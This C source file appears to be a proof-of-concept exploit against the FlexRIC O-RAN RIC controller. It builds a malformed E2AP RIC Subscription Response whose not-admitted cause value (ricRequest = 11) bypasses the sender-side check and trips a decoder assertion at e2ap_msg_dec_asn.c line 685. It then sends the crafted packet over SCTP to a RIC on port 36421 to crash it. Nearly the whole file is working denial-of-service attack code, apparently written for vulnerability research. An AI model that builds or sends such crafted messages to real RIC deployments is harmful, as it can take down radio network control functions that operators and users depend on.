/* PB1-SIM-002 v4: Crash at e2ap_msg_dec_asn.c:685
 * Directly constructs the ASN.1 PDU for a RIC Subscription Response with
 * cause.ricRequest = 11, bypassing FlexRIC's copy_cause encoder (which also
 * asserts < 11). Uses asn1c types and ASN_SEQUENCE_ADD.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>

#include "E2AP-PDU.h"
#include "SuccessfulOutcome.h"
#include "RICsubscriptionResponse.h"
#include "RICaction-Admitted-Item.h"
#include "RICaction-NotAdmitted-Item.h"
#include "Cause.h"
#include "ProtocolIE-Field.h"
#include "asn_SEQUENCE_OF.h"

#define E2AP_PPID 18

int main(void) {
    int rc;
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_successfulOutcome;

    SuccessfulOutcome_t *so = calloc(1, sizeof(SuccessfulOutcome_t));
    if (!so) { fprintf(stderr, "alloc fail\n"); return 1; }
    pdu.choice.successfulOutcome = so;
    so->procedureCode = 8; /* ProcedureCode_id_RICsubscription */
    so->criticality = Criticality_reject;
    so->value.present = SuccessfulOutcome__value_PR_RICsubscriptionResponse;

    RICsubscriptionResponse_t *resp = &so->value.choice.RICsubscriptionResponse;

    /* IE 1: RICrequestID (id=29) */
    RICsubscriptionResponse_IEs_t *ie1 = calloc(1, sizeof(*ie1));
    ie1->id = 29;
    ie1->criticality = Criticality_reject;
    ie1->value.present = RICsubscriptionResponse_IEs__value_PR_RICrequestID;
    ie1->value.choice.RICrequestID.ricRequestorID = 1021;
    ie1->value.choice.RICrequestID.ricInstanceID = 0;
    rc = ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie1);
    if (rc) { fprintf(stderr, "ie1 add fail\n"); return 1; }

    /* IE 2: RANfunctionID (id=5) */
    RICsubscriptionResponse_IEs_t *ie2 = calloc(1, sizeof(*ie2));
    ie2->id = 5;
    ie2->criticality = Criticality_reject;
    ie2->value.present = RICsubscriptionResponse_IEs__value_PR_RANfunctionID;
    ie2->value.choice.RANfunctionID = 2;
    rc = ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie2);
    if (rc) { fprintf(stderr, "ie2 add fail\n"); return 1; }

    /* IE 3: RICaction-Admitted-List (id=17, 1 item) */
    RICsubscriptionResponse_IEs_t *ie3 = calloc(1, sizeof(*ie3));
    ie3->id = 17;
    ie3->criticality = Criticality_reject;
    ie3->value.present = RICsubscriptionResponse_IEs__value_PR_RICaction_Admitted_List;

    RICaction_Admitted_ItemIEs_t *adm = calloc(1, sizeof(*adm));
    adm->id = 14;
    adm->criticality = Criticality_ignore;
    adm->value.present = RICaction_Admitted_ItemIEs__value_PR_RICaction_Admitted_Item;
    adm->value.choice.RICaction_Admitted_Item.ricActionID = 0;
    rc = ASN_SEQUENCE_ADD(&ie3->value.choice.RICaction_Admitted_List.list, adm);
    if (rc) { fprintf(stderr, "adm add fail\n"); return 1; }

    rc = ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie3);
    if (rc) { fprintf(stderr, "ie3 add fail\n"); return 1; }

    /* IE 4: RICaction-NotAdmitted-List (id=18, 1 item with cause.ricRequest=11) */
    RICsubscriptionResponse_IEs_t *ie4 = calloc(1, sizeof(*ie4));
    ie4->id = 18;
    ie4->criticality = Criticality_reject;
    ie4->value.present = RICsubscriptionResponse_IEs__value_PR_RICaction_NotAdmitted_List;

    RICaction_NotAdmitted_ItemIEs_t *nadm = calloc(1, sizeof(*nadm));
    nadm->id = 15;
    nadm->criticality = Criticality_reject;
    nadm->value.present = RICaction_NotAdmitted_ItemIEs__value_PR_RICaction_NotAdmitted_Item;
    nadm->value.choice.RICaction_NotAdmitted_Item.ricActionID = 1;
    nadm->value.choice.RICaction_NotAdmitted_Item.cause.present = Cause_PR_ricRequest;
    /* 11 = control_failed_to_execute — in root PER range (0..13) but exceeds
       assert(< 11) in e2ap_dec_subscription_response at line 685 */
    nadm->value.choice.RICaction_NotAdmitted_Item.cause.choice.ricRequest = 11;

    rc = ASN_SEQUENCE_ADD(&ie4->value.choice.RICaction_NotAdmitted_List.list, nadm);
    if (rc) { fprintf(stderr, "nadm add fail\n"); return 1; }

    rc = ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie4);
    if (rc) { fprintf(stderr, "ie4 add fail\n"); return 1; }

    printf("PDU constructed: %d IEs\n", resp->protocolIEs.list.count);

    /* Encode to PER */
    uint8_t buf[8192];
    asn_enc_rval_t er = asn_encode_to_buffer(NULL, ATS_ALIGNED_BASIC_PER,
                                              &asn_DEF_E2AP_PDU, &pdu,
                                              buf, sizeof(buf));
    if (er.encoded < 0) {
        fprintf(stderr, "PER encode failed at %s\n",
                er.failed_type ? er.failed_type->name : "?");
        /* Debug: check constraints */
        char errbuf[512];
        size_t errlen = sizeof(errbuf);
        if (asn_check_constraints(&asn_DEF_E2AP_PDU, &pdu, errbuf, &errlen))
            fprintf(stderr, "Constraint violation: %s\n", errbuf);
        /* Debug: try XER output */
        asn_enc_rval_t xer = asn_encode_to_buffer(NULL, ATS_CANONICAL_XER,
                                                    &asn_DEF_E2AP_PDU, &pdu,
                                                    buf, sizeof(buf));
        if (xer.encoded > 0) {
            buf[(xer.encoded+7)/8] = 0;
            fprintf(stderr, "XER:\n%s\n", buf);
        }
        return 1;
    }
    size_t n = (er.encoded + 7) / 8;
    printf("PER encoded %zu bytes\n", n);

    /* Debug: write PER to file */
    FILE *fp = fopen("/tmp/pb1_002_crafted.per", "wb");
    if (fp) { fwrite(buf, 1, n, fp); fclose(fp); printf("Wrote /tmp/pb1_002_crafted.per\n"); }

    /* Verify round-trip */
    E2AP_PDU_t *dec = NULL;
    asn_dec_rval_t dr = asn_decode(NULL, ATS_ALIGNED_BASIC_PER,
                                    &asn_DEF_E2AP_PDU, (void **)&dec,
                                    buf, n);
    if (dr.code != RC_OK) {
        fprintf(stderr, "Round-trip FAILED code=%d consumed=%zu\n", dr.code, dr.consumed);
    } else {
        printf("Round-trip OK consumed=%zu\n", dr.consumed);
        ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, dec);
    }

    /* Send via SCTP */
    int fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (fd < 0) { perror("socket"); return 1; }

    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(36421);
    inet_pton(AF_INET, "127.0.0.1", &addr.sin_addr);

    if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect"); close(fd); return 1;
    }
    printf("Connected to RIC\n");

    int ret = sctp_sendmsg(fd, buf, n, NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    if (ret < 0) { perror("sctp_sendmsg"); close(fd); return 1; }
    printf("Sent %d bytes\n", ret);

    usleep(2000000);
    close(fd);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return 0;
}
